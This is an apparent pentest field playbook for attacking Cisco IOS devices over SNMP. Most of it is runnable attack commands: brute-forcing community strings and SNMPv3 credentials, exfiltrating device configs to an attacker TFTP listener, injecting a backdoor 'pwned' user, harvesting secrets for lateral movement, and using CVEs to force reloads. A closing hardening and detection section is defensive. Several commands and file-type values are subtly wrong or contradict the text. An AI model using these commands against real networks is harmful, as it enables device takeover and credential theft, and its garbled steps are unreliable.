# Cisco SNMP Pentest Field Playbook

Target surface: Cisco IOS / IOS XE devices reachable on 161/UDP (queries) and 162/UDP (traps). SNMP v1/v2c communities and SNMPv3 users are plaintext-equivalent credentials; the goal of most engagements is to convert a read-only community into an RW community or SNMPv3 RW user, then use `CISCO-CONFIG-COPY-MIB` to pull or push configuration without CLI access.

---

## SNMP Community String Brute-Force

**When to use:** Target device answers on 161/UDP and you hold no valid community string, or you want to test whether a previously "removed" community still authenticates. Community strings are plaintext; default/known values (`private`, `public`, `cisco`, `enable`) are still widespread in field gear.

1. Confirm the service is up and determine version before brute-forcing — a fingerprint of "SNMPv3" does not mean v1/v2c is closed, and vice versa. Cisco gear routinely exposes v1/v2c and v3 side by side.

2. Brute-force with `onesixtyone`, using one community per line in the wordlist and one host per line in the target list.

```
onesixtyone -c community_strings.txt -i targets.txt
```

3. Alternative: Nmap NSE `snmp-brute` against a range. Requires `-sU` scan and `-p161`.

```
nmap -sU -p161 --script snmp-brute --script-args brute.community=wordlist 10.0.0.0/24
```

4. Alternative: Hydra SNMP module against a single host.

```
hydra -P wordlist.txt -s 161 10.10.10.1 snmp
```

5. Validate any recovered string for access level — an RO community only permits reads; escalate to an RW community by continuing the wordlist.

```
snmpget -v2c -c private -c RO 192.168.66.1 1.3.6.1.2.1.1.1.0
snmpget -v2c -c private 192.168.66.1 1.3.6.1.2.1.1.1.0
```

6. Record which community grants write access; write access is confirmed by a successful `snmpset` on a writable MIB, or by the config-copy workflow below.

Preconditions: UDP/161 reachable, no aggressive rate-limiting; brute-forcing can trip `snmp-server` view/ACL restrictions or trigger SNMP trap storms on monitored devices.

---

## SNMPv3 User Enumeration and Password Guessing

**When to use:** The device only exposes SNMPv3 (no community responds). Even read-only v3 users are valuable — a recovered RW v3 user unlocks the same config-copy MIB as an RW community.

1. Enumerate users and guess auth/priv passphrases. Use separate user and password lists; the same list is commonly used for both auth and priv keys.

```
./snmpwn.rb --hosts targets.txt --users users.txt --passlist passwords.txt --enclist passwords.txt
```

2. Confirm the recovered user's security level and access mode (authNoPriv / authPriv, RO vs RW).

```
snmpget -v3 -u netmon -l authPriv -a SHA -A 'AuthPass!' -x AES -X 'PrivPass!' 192.168.66.1 1.3.6.1.2.1.1.1.0
```

3. Escalate: attempt the config-copy MIB with the recovered user. If the user is RO, the copy operation will fail with `authorizationError` — find a RW user or an RW community instead.

Preconditions: SNMPv3 enabled; auth protocol must match device policy (`SHA`/`SHA-2 256`), privacy protocol must be supported by the platform (`AES`/`AES-256`, `3DES` on older releases).

---

## Stand Up a TFTP Listener for Config Transfer

**When to use:** The device supports only TFTP/SCP for outbound config copy and you need a server it can reach. Required before running the Nmap `snmp-ios-config` script, the manual `snmpset` sequence, Metasploit's `cisco_config_tftp`, or `cisco-snmp-pwner`.

1. Choose a host address the device can route to (management subnet), and confirm 69/UDP is open toward it — some device ACLs block TFTP while permitting SNMP.

2. Run a TFTP server bound to that address. `atftpd` is the common choice.

```
sudo python3 -m atftpd --listen --port 69 --address 10.10.14.8 /tmp/cisco-dump
```

3. Keep the directory writable and empty per engagement; the device writes the config file with the name you supply in `ccCopyFileName`.

4. If the platform supports the Secure Copy extension, SCP is an alternative transport; otherwise default to TFTP. Note that TFTP is unauthenticated and the config lands unencrypted on disk.

---

## Dump Configuration via CISCO-CONFIG-COPY-MIB (Nmap)

**When to use:** You hold an RW community or RW SNMPv3 user and want the running-config without CLI access. Fastest path to a full config dump; use when you do not need to control the exact file names or the row sequence.

1. Run the Nmap NSE script. It orchestrates the copy operation itself and prints the resulting configuration to stdout. Pass the community and desired SNMP version via script args.

```
nmap -sU -p161 --script snmp-ios-config \
--script-args creds.snmp=:private,snmp.version=v2c 192.168.66.1
```

2. If the script reports failure, capture the MIB row state and fail cause manually (next technique) — the usual causes are wrong file type, unreachable TFTP server, or RO credentials.

3. For SNMPv3, the equivalent parameters are the auth/priv details and the v3 username.

```
nmap -sU -p161 --script snmp-ios-config \
--script-args creds.snmp=netmon,snmp.version=v3,authProtocol=SHA,authPassword=AuthPass!,privProtocol=AES,privPassword=PrivPass! 192.168.66.1
```

Preconditions: RW credentials; reachable TFTP server with 69/UDP; the CISCO-CONFIG-COPY-MIB (1.3.6.1.4.1.9.9.96) present — present on IOS/IOS XE, absent on IOS XR.

---

## Manual Config Copy via snmpset

**When to use:** You need precise control over source file type, destination file type, filename, and row id — required when pushing a config or when the Nmap script is unavailable. Also the reliable way to read the copy state and fail cause.

1. Choose a fresh row id. Row identifiers are one-shot: reusing a row within five minutes returns `inconsistentValue`. Pick a new id per operation.

2. Set the copy parameters. Source file type `4` = running-config, destination file type `1` = network file (TFTP server).

```
snmpset -v2c -c private -m +CISCO-CONFIG-COPY-MIB 192.168.66.1 \
ccCopyProtocol.1234 i 1 \
ccCopySourceFileType.1234 i 4 \
ccCopyDestFileType.1234 i 4 \
ccCopyServerAddress.1234 a 10.10.14.8 \
ccCopyFileName.1234 s backup.cfg \
ccCopyEntryRowStatus.1234 i 4
```

3. Poll state and failure cause. `ccCopyState` reports progress; `ccCopyFailCause` explains a failed copy (bad server address, no route, permission denied).

```
snmpget -v2c -c private -m +CISCO-CONFIG-COPY-MIB 192.168.66.1 \
ccCopyState.1234 ccCopyFailCause.1234
```

4. Destroy the row after the copy completes so the entry does not linger and block row-id reuse.

```
snmpset -v2c -c private -m +CISCO-CONFIG-COPY-MIB 192.168.66.1 \
ccCopyEntryRowStatus.1234 i 6
```

5. Retrieve the file from the TFTP server directory and preserve it as engagement evidence.

Preconditions: RW credentials; `snmpwalk`/`snmpget` with MIB module `+CISCO-CONFIG-COPY-MIB`; net-snmp installed; outbound 69/UDP from device to your listener.

---

## Merge vs Replace: Choosing the Destination File Type

**When to use:** You are writing configuration back to the device (adding a local user, enabling SSH, loosening AAA) and must not clobber the device. This is the single most destructive decision in the SNMP write path.

1. Use `networkFile` → `runningConfig` (source `4`, destination `4` per the table above) for **merges**: your file is merged into the live configuration. Safe for adding a local user, enabling SSH, or relaxing AAA, and it survives in the running config for the current boot.

2. Use `networkFile` → `startupConfig` (source `4`, destination `2`) for **replacement**: it overwrites NVRAM. Only do this with a complete, known-good configuration file — a partial file will leave the device unbootable or silently revert settings.

3. Before merging, pull the current running-config, edit it locally, and push the whole file back. Merging a full edited config is equivalent in effect to replacement for most settings, without the NVRAM risk.

4. Remember that the running-config merge does not persist to startup-config unless you also write startup-config afterward; `write memory` requires CLI access, so plan for a bootstrap that survives reload, or accept the change is lost on reboot.

5. After any write, verify by reading back the relevant OID or re-reading the config.

Preconditions: RW credentials; ability to receive a config file at the target address; for startupConfig destination, a full configuration file.

---

## Automated Dump and Write-Back (cisco-snmp-pwner)

**When to use:** You want a repeatable workflow for both exfiltrating the config and injecting a new local user without hand-writing `snmpset` sequences. Requires sudo because it binds a TFTP listener on 69/UDP.

1. Dump the device configuration.

```
sudo cisco-snmp-pwner dump --listen 10.10.14.8 --target 192.168.66.1 \
--version 2c --communitystring private
```

2. Add a local user via SNMP.

```
sudo cisco-snmp-pwner add-user --listen 10.10.14.8 --target 192.168.66.1 \
--version 2c --communitystring private \
--username pwned --password 'allYourCisc0AreBelongToUs$'
```

3. If the injected user does not appear after reload, account for CVE-2025-20151: long `snmp-server user` lines (auth + priv + ACL) can be truncated at the 255-character limit, silently dropping the ACL. Keep the user line short, or recreate the user with type 6 encryption on newer IOS XE releases.

Preconditions: sudo privileges; 69/UDP bindable on the listener host; RW community or RW v3 user; the tool must be able to route the device to the listener address.

---

## Metasploit Modules

**When to use:** You are working inside a Metasploit session and want to reuse its credential store, encoders, or pivoting, rather than standalone net-snmp commands.

1. Enumerate device inventory, VLANs, interface descriptions, ARP tables.

```
use auxiliary/scanner/snmp/snmp_enum
set RHOSTS 10.10.100.10
set COMMUNITY private
run
```

2. Download running-config/startup-config over TFTP via the same MIB.

```
use auxiliary/scanner/snmp/cisco_config_tftp
set RHOSTS 10.10.100.10
set COMMUNITY private
set OUTPUTDIR /tmp/cisco-configs
run
```

3. Read the results: `cisco_config_tftp` writes the retrieved config to `OUTPUTDIR`; `snmp_enum` output typically contains interface/IP/VLAN data useful for pivoting to adjacent segments.

Preconditions: Metasploit framework with the SNMP aux modules; RW community for the config module; a TFTP server path the device can reach.

---

## Post-Exploitation from Harvested Config

**When to use:** A dumped config revealed management-plane credentials. These are the fastest path to full device control.

1. Extract and test TACACS+/RADIUS shared secrets and AAA command method lists (local, TACACS+, RADIUS) — a TACACS+ secret can be forged to obtain privilege 15 authorization on other devices.

2. Test SNMP communities, SNMPv3 users, enable passwords, and `username`/`secret`/`password` lines discovered in the config against the same device and its siblings.

3. Harvest SSH keys, `crypto` keys, and certificates for lateral movement, and check for VPN concentrator profiles.

4. Check for configuration drift: a config containing `snmp-server host` trap targets reveals other monitoring infrastructure.

---

## 2024–2025 Cisco SNMP Vulnerabilities

**When to use:** You already hold a community string or v3 user and want to escalate impact beyond data theft — authenticated DoS, reload, or RCE. All of these require valid SNMP credentials first; exploitability is credential-gated.

| CVE | Year | Affected feature | Practical use |
|---|---|---|---|
| CVE-2025-20352 | 2025 | SNMP parser stack overflow | Crafted SNMP packet turns a stolen RO community or valid v3 user into authenticated DoS; on IOS XE with additional admin/privilege-15 credentials, root RCE. |
| CVE-2025-20169 – CVE-2025-20176 | 2025 | Multiple SNMP request parsing bugs | Authenticated crafted requests force device reloads across v1/v2c/v3 — useful when you only hold telemetry credentials and need an outage window. |
| CVE-2025-20151 | 2025 | SNMPv3 configuration persistence | Long `snmp-server user ... access` lines truncated on reload, leaving the user without the expected ACL and allowing polling from sources that should be denied. |
| CVE-2024-20373 | 2024 | IPv4 ACL handling | Extended named IPv4 ACLs may appear attached to SNMP while not being enforced — "restricted to NMS only" may be false even with known-good credentials. |

1. Verify the firmware version and confirm the advisory applies before attempting anything.

2. Test the ACL bypass hypothesis (CVE-2024-20373): poll from a source that the configured ACL should deny. If the device answers, the restriction is not enforced.

3. For reload/DoS outcomes, prefer controlled demonstration — reload during an agreed window rather than an uncontrolled outage.

4. RCE path (CVE-2025-20352) requires IOS XE plus separate admin or privilege-15 credentials; a community string alone does not reach root.

Preconditions: valid community string or SNMPv3 user for every item above; IOS/IOS XE version within the advisory's affected range.

---

## Hardening and Detection

**When to use:** Defensive review of Cisco SNMP configuration, or reporting findings back to the device owner with remediation steps.

1. Upgrade IOS / IOS XE to a fixed release covering the CVEs listed above.

2. Prefer SNMPv3 with authPriv; on IOS XE releases supporting SHA-2, prefer `sha-2 256` over the legacy `sha` keyword (which means SHA-1), and the strongest privacy algorithm supported by both device and NMS.

```
snmp-server group SECURE v3 priv
snmp-server user monitor SECURE v3 auth sha-2 256 priv aes 256
```

3. Bind SNMP to a management VRF and restrict with a supported ACL type. On releases affected by CVE-2024-20373, extended named IPv4 ACLs could be attached without enforcement — patch, or use a standard named/numbered ACL until fixed.

4. Validate the serialized `snmp-server user` line after save/reload: long auth/priv/ACL combinations exceed the 255-character limit and silently drop the ACL on reboot (CVE-2025-20151). On newer IOS XE releases, recreate users with type 6 encryption.

5. Disable RW communities. Where operationally required, scope them with ACL and a view.

```
snmp-server community RW 99 view SysView
```

6. If patching lags behind the 2025 parser bugs, use an SNMP view to exclude the advisory-listed OIDs until the device is upgraded.

7. Detect abuse in this order of signal strength:

| Signal | Source | Indicates |
|---|---|---|
| UDP/161 spike or unexpected source addresses | SNMP server / NMS logs | Community brute-force or unauthorized polling |
| `CISCO-CONFIG-MAN-MIB::ccmHistoryEventConfigSource` events | Device MIB walk | Out-of-band configuration change via SNMP |
| Outbound TFTP/SCP transfer from infrastructure devices | Network egress / TFTP logs | Configuration exfiltration (config-copy abuse) |
| `ccCopyEntryRowStatus` / `ccCopyState` activity | Device MIB | Config-copy MIB activity, benign or hostile |

8. Note that trap reception (162/UDP) is a separate exposure: an unauthenticated attacker able to send traps can spoof monitoring events or flood a trap receiver.

---

## Command Reference

```
# Community test
snmpget -v2c -c private 192.168.66.1 1.3.6.1.2.1.1.1.0

# SNMPv3 read
snmpget -v3 -u netmon -l authPriv -a SHA -A 'AuthPass!' -x AES -X 'PrivPass!' 192.168.66.1 1.3.6.1.2.1.1.1.0

# Config copy parameters and row lifecycle
snmpset -v2c -c private -m +CISCO-CONFIG-COPY-MIB <target> ccCopyProtocol.<row> i 1 \
  ccCopySourceFileType.<row> i 4 ccCopyDestFileType.<row> i 4 \
  ccCopyServerAddress.<row> a <listener> ccCopyFileName.<row> s <name> ccCopyEntryRowStatus.<row> i 4
snmpget -v2c -c private -m +CISCO-CONFIG-COPY-MIB <target> ccCopyState.<row> ccCopyFailCause.<row>
snmpset -v2c -c private -m +CISCO-CONFIG-COPY-MIB <target> ccCopyEntryRowStatus.<row> i 6

# OID walking
snmpwalk -v2c -c private 192.168.66.1 1.3.6.1.4.1.9
```
